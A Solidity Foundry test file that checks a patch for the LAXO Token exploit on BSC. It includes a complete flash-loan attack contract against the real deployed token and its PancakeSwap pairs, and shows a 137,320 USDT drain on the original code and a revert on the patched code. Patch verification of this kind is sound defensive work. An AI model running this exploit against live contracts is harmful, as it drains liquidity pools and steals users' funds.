// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.23;

import "./LAXO_Token_exp.sol"; // AttackContract (the PoC's attack) + basetest.sol + interface.sol

// Patch verification for the LAXO Token exploit, BSC, Feb 2026.
//
// The fix (patch/fix.diff): LAXOToken._transfer() no longer burns LAXO out of the
// LAXO/USDT pair (`super._transfer(uniswapV2Pair, DEAD, actualBurn)`) and no longer calls
// `pair.sync()` on a sell. That burn ran BEFORE the sale was priced, so a seller sold into a
// curve it had just shrunk: the pair lost up to 95% of the sale amount in LAXO with no USDT
// leaving, `k` collapsed and the seller's LAXO bought far more USDT than it should.
//
// patch/runtime/<laxo>.hex is the patched source (patch/src/contracts/LAXOToken.sol)
// compiled by patch/build-runtime.py with the on-chain settings (solc 0.8.20, optimizer
// 200 runs, shanghai), after it checks that the verified source reproduces the deployed
// runtime; the four immutables are copied from the deployed code.
//
// Run offline: _shared/run_poc.sh 2026-02-LAXO_Token_exp --match-path test/LAXO_Token_patch.sol -vv
//
// anvil_state.json stores a one-byte code "0x00" at two addresses that are empty at the fork
// block: this test contract's first CREATE address (where the attack contract is deployed)
// and the LAXO/WBNB pair the attack's addLiquidityETH creates (the factory's getPair returns
// 0 there). Both make the deployment collide (the original testExploit() fails in setUp() with
// CreateCollision for that reason); setUp() clears them, restoring the fork-block state.

/// The PoC's attack without its three require() checks pinned to the historical numbers:
/// same flash loan, same buy, same LP round-trip, same transfer into the pair, and a final
/// dump of whatever LAXO actually reached the pair, priced from the pair's live reserves.
/// Reports the result instead of requiring a profit, so the patched run can be measured.
contract UnpinnedAttack {
    IERC20 busd = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IERC20 laxo = IERC20(0x62951CaD7659393BF07fbe790cF898A3B6d317CB);
    Uni_Pair_V3 pancake = Uni_Pair_V3(0x4f31Fa980a675570939B737Ebdde0471a4Be40Eb);
    IPancakePair wbnb_pair = IPancakePair(0x78A4bb0b1D32fedbd8baC49055649030DCDe7985);
    IPancakePair busd_pair = IPancakePair(0xF05a6361e6F851BbFf39C4f1d9aD4b661d3180B3);
    IUniswapV2Router router = IUniswapV2Router(payable(0x10ED43C718714eb63d5aA57B78B54704E256024E));
    uint256 constant deadline = 1_771_774_364;
    uint256 constant LOAN = 350_000 ether;
    uint256 constant REPAY = 350_175 ether;

    uint256 public usdtOut; // USDT the final dump paid
    uint256 public usdtAfterDump; // USDT held before repaying the loan

    function start() external {
        pancake.flash(address(this), LOAN, 0, "");
    }

    function pancakeV3FlashCallback(uint256, uint256, bytes calldata) external {
        busd.approve(address(router), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(busd);
        path[1] = address(laxo);
        router.swapExactTokensForTokensSupportingFeeOnTransferTokens(LOAN, 0, path, address(router), deadline);

        laxo.approve(address(router), type(uint256).max);
        router.addLiquidityETH{value: address(this).balance}(address(laxo), 10_000, 0, 0, address(this), deadline);
        wbnb_pair.approve(address(router), type(uint256).max);
        router.removeLiquidityETHSupportingFeeOnTransferTokens(address(laxo), 100_000, 0, 0, address(this), deadline);

        laxo.transfer(address(busd_pair), laxo.balanceOf(address(busd_pair)));

        (uint256 reserve0, uint256 reserve1,) = busd_pair.getReserves(); // USDT, LAXO
        uint256 laxoIn = laxo.balanceOf(address(busd_pair)) - reserve1;
        usdtOut = router.getAmountOut(laxoIn, reserve1, reserve0);
        busd_pair.swap(usdtOut, 0, address(this), new bytes(0));
        usdtAfterDump = busd.balanceOf(address(this));
        require(usdtAfterDump >= REPAY, "cannot repay the flash loan");
        busd.transfer(address(pancake), REPAY);
    }

    receive() external payable {}
}

contract LAXOTokenPatchTest is Test {
    address constant LAXO = 0x62951CaD7659393BF07fbe790cF898A3B6d317CB;
    string constant PATCHED_RUNTIME = "patch/runtime/0x62951cad7659393bf07fbe790cf898a3b6d317cb.hex";

    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IERC20 constant laxo = IERC20(LAXO);
    IPancakePair constant PAIR = IPancakePair(0xF05a6361e6F851BbFf39C4f1d9aD4b661d3180B3); // token0 USDT, token1 LAXO
    IUniswapV2Router constant ROUTER = IUniswapV2Router(payable(0x10ED43C718714eb63d5aA57B78B54704E256024E));
    address constant DEAD = address(0xdead);
    address constant FIRST_CREATE = 0x5615dEB798BB3E4dFa0139dFa1b3D433Cc23b72f;
    address constant LAXO_WBNB_PAIR = 0x78A4bb0b1D32fedbd8baC49055649030DCDe7985;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 82730140); // blocknumber = 82_730_141
        vm.etch(FIRST_CREATE, "");
        vm.etch(LAXO_WBNB_PAIR, "");
        vm.label(LAXO, "LAXO");
        vm.label(address(PAIR), "LAXO/USDT pair");
    }

    function _applyPatch() internal {
        vm.etch(LAXO, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The PoC's setUp(): 1 LAXO (deal, adjust=false) and 1e14 wei BNB for the LP round-trip.
    function _seed(address a) internal {
        deal(LAXO, a, 1_000_000_000_000_000_000, false);
        vm.deal(a, 100_000_000_000_000);
    }

    function _deployAttack() internal returns (AttackContract attack) {
        attack = new AttackContract();
        _seed(address(attack));
    }

    function _deployUnpinned() internal returns (UnpinnedAttack attack) {
        attack = new UnpinnedAttack();
        _seed(address(attack));
    }

    function _product() internal view returns (uint256) {
        (uint112 r0, uint112 r1,) = PAIR.getReserves();
        return uint256(r0) * uint256(r1);
    }

    /// Control: on the original LAXOToken the PoC's attack nets 137,320.18 USDT.
    function test_vulnerable_exploitProfits() public {
        uint256 pairUsdtBefore = USDT.balanceOf(address(PAIR));
        uint256 ownerBefore = USDT.balanceOf(address(this)); // the fork state gives this address 26.54 USDT
        AttackContract attack = _deployAttack();
        attack.start();
        uint256 profit = USDT.balanceOf(address(this)) - ownerBefore;
        emit log_named_decimal_uint("vulnerable: attacker profit USDT", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT after", USDT.balanceOf(address(PAIR)), 18);
        assertEq(profit, 137_320_176_743_718_966_418_330, "the original LAXOToken is drained");
    }

    /// The same attack against the patched LAXOToken: the sell-as-transfer no longer burns
    /// the pair's LAXO, so the final dump is priced on an unshrunk curve and the PoC's own
    /// `amountOut check` fails; the whole flash-loan transaction reverts and the pair keeps
    /// every USDT and LAXO.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairUsdtBefore = USDT.balanceOf(address(PAIR));
        uint256 pairLaxoBefore = laxo.balanceOf(address(PAIR));
        uint256 deadBefore = laxo.balanceOf(DEAD);
        uint256 ownerBefore = USDT.balanceOf(address(this));
        AttackContract attack = _deployAttack();
        vm.expectRevert(bytes("amountOut check"));
        attack.start();
        assertEq(USDT.balanceOf(address(this)), ownerBefore, "no USDT profit");
        assertEq(USDT.balanceOf(address(attack)), 0, "attack contract holds no USDT");
        assertEq(USDT.balanceOf(address(PAIR)), pairUsdtBefore, "pair keeps its USDT");
        assertEq(laxo.balanceOf(address(PAIR)), pairLaxoBefore, "pair keeps its LAXO");
        assertEq(laxo.balanceOf(DEAD), deadBefore, "nothing burned");
    }

    /// Control for the test below: without the pinned checks the attack still profits on the
    /// original code (same number as the PoC).
    function test_vulnerable_unpinnedAttackProfits() public {
        UnpinnedAttack attack = _deployUnpinned();
        attack.start();
        emit log_named_decimal_uint("vulnerable unpinned: USDT from the dump", attack.usdtOut(), 18);
        emit log_named_decimal_uint("vulnerable unpinned: USDT left after repaying", USDT.balanceOf(address(attack)), 18);
        assertEq(USDT.balanceOf(address(attack)), 137_320_176_743_718_966_418_330, "same profit as the PoC");
    }

    /// The attack with its numbers computed from live state instead of pinned: on the
    /// patched code the final dump pays less than the 350,175 USDT owed, so the flash loan
    /// cannot be repaid and the transaction reverts. The attack is unprofitable, not just
    /// tripped by a hardcoded check.
    function test_patched_unpinnedAttackCannotRepay() public {
        _applyPatch();
        uint256 pairUsdtBefore = USDT.balanceOf(address(PAIR));
        uint256 pairLaxoBefore = laxo.balanceOf(address(PAIR));
        UnpinnedAttack attack = _deployUnpinned();
        vm.expectRevert(bytes("cannot repay the flash loan"));
        attack.start();
        assertEq(USDT.balanceOf(address(attack)), 0, "no USDT profit");
        assertEq(USDT.balanceOf(address(PAIR)), pairUsdtBefore, "pair keeps its USDT");
        assertEq(laxo.balanceOf(address(PAIR)), pairLaxoBefore, "pair keeps its LAXO");
    }

    /// The numbers behind the revert above: the same steps run from the attack contract's
    /// address with the 350,000 USDT the loan would provide, stopping before the dump.
    function test_patched_dumpPaysLessThanLoan() public {
        _applyPatch();
        _assertPatchedDumpPaysLessThanLoan(_deployUnpinned());
    }

    function _assertPatchedDumpPaysLessThanLoan(UnpinnedAttack attack) internal {
        // Same steps as UnpinnedAttack.pancakeV3FlashCallback up to the dump, run from the
        // attack contract's address so fee exclusions and balances are identical.
        deal(address(USDT), address(attack), 350_000 ether);
        address[] memory path = new address[](2);
        path[0] = address(USDT);
        path[1] = LAXO;
        vm.startPrank(address(attack));
        USDT.approve(address(ROUTER), type(uint256).max);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(350_000 ether, 0, path, address(ROUTER), 1_771_774_364);
        laxo.approve(address(ROUTER), type(uint256).max);
        ROUTER.addLiquidityETH{value: address(attack).balance}(LAXO, 10_000, 0, 0, address(attack), 1_771_774_364);
        IERC20(0x78A4bb0b1D32fedbd8baC49055649030DCDe7985).approve(address(ROUTER), type(uint256).max);
        ROUTER.removeLiquidityETHSupportingFeeOnTransferTokens(LAXO, 100_000, 0, 0, address(attack), 1_771_774_364);
        uint256 kBefore = _product();
        uint256 deadBefore = laxo.balanceOf(DEAD);
        laxo.transfer(address(PAIR), laxo.balanceOf(address(PAIR)));
        vm.stopPrank();
        (uint256 reserve0, uint256 reserve1,) = PAIR.getReserves();
        uint256 laxoIn = laxo.balanceOf(address(PAIR)) - reserve1;
        uint256 out = ROUTER.getAmountOut(laxoIn, reserve1, reserve0);
        emit log_named_decimal_uint("patched: LAXO the attacker dumps", laxoIn, 18);
        emit log_named_decimal_uint("patched: USDT the dump would pay", out, 18);
        emit log_named_decimal_uint("patched: flash loan + fee owed", 350_175 ether, 18);
        assertEq(laxo.balanceOf(DEAD), deadBefore, "the sell burned nothing from the pair");
        assertGe(_product(), kBefore, "k did not shrink");
        assertLt(out, 350_175 ether, "the dump cannot repay the flash loan");
    }

    /// An honest seller on the patched token: a router sale pays USDT, nothing is burned
    /// out of the pair and the pair's reserve product does not shrink.
    function test_patched_honestSellWorksWithoutPoolBurn() public {
        _applyPatch();
        (uint256 deadBefore, uint256 kBefore, uint256 kAfter, uint256 got, uint256 pairLaxoBefore, uint256 pairLaxoAfter) =
            _honestSell();
        assertGt(got, 0, "seller receives USDT");
        assertEq(laxo.balanceOf(DEAD), deadBefore, "no LAXO burned from the pair");
        assertGe(kAfter, kBefore, "reserve product does not shrink");
        assertGt(pairLaxoAfter, pairLaxoBefore, "the pair holds more LAXO after a sale");
    }

    /// Control: the same sale on the original token burns LAXO out of the pair and shrinks k.
    function test_vulnerable_honestSellBurnsPoolReserve() public {
        (uint256 deadBefore, uint256 kBefore, uint256 kAfter,,,) = _honestSell();
        assertGt(laxo.balanceOf(DEAD), deadBefore, "LAXO burned from the pair");
        assertLt(kAfter, kBefore, "reserve product shrinks");
    }

    function _honestSell()
        internal
        returns (uint256 deadBefore, uint256 kBefore, uint256 kAfter, uint256 got, uint256 pairLaxoBefore, uint256 pairLaxoAfter)
    {
        address alice = makeAddr("alice");
        deal(LAXO, alice, 100_000 ether, false);
        address[] memory path = new address[](2);
        path[0] = LAXO;
        path[1] = address(USDT);
        deadBefore = laxo.balanceOf(DEAD);
        kBefore = _product();
        pairLaxoBefore = laxo.balanceOf(address(PAIR));
        vm.startPrank(alice);
        laxo.approve(address(ROUTER), type(uint256).max);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(10_000 ether, 0, path, alice, block.timestamp);
        vm.stopPrank();
        got = USDT.balanceOf(alice);
        kAfter = _product();
        pairLaxoAfter = laxo.balanceOf(address(PAIR));
        emit log_named_decimal_uint("seller sold LAXO", 10_000 ether, 18);
        emit log_named_decimal_uint("seller received USDT", got, 18);
        emit log_named_decimal_uint("LAXO burned to 0xdead by the sale", laxo.balanceOf(DEAD) - deadBefore, 18);
        emit log_named_decimal_uint("pair LAXO before", pairLaxoBefore, 18);
        emit log_named_decimal_uint("pair LAXO after", pairLaxoAfter, 18);
    }
}
